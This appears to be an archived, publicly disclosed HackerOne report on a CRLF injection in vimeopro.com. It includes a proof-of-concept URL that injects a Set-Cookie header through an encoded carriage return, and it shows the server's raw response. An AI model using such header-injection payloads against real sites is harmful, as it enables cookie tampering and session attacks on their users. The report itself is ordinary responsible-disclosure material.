---
title: "[vimeopro.com] CRLF Injection"
type: raw-vuln-report
source: hackerone
program: vimeo
platform_id: "39181"
url: https://hackerone.com/reports/39181
state: closed
published: 2016-10-24
submitted: 2014-12-12
fetched_at: 2026-11-04
immutable: true
---

# [vimeopro.com] CRLF Injection

## Report Details
- **Report ID**: 39181
- **URL**: https://hackerone.com/reports/39181
- **State**: Closed
- **Severity**: N/A
- **Submitted**: 2014-12-12T19:33:03.836Z
- **Disclosed**: 2016-10-24T21:45:00.298Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: vimeo

## Vulnerability Information
PoC (for any browser other than FireFox)
http://www.vimeopro.com/crlftest%0dSet-Cookie:test=test;domain=.vimeopro.com

HTTP Response:
HTTP/1.1 301 Moved Permanently\r\n
Date: Fri, 12 Dec 2014 19:28:49 GMT\r\n
Server: Apache\r\n
Location: http://vimeopro.com/crlftest\r
Set-Cookie:test=test;domain=.vimeopro.com\r\n

Result:
Creating a cookie-param "test=test"

## Attachments
No attachments
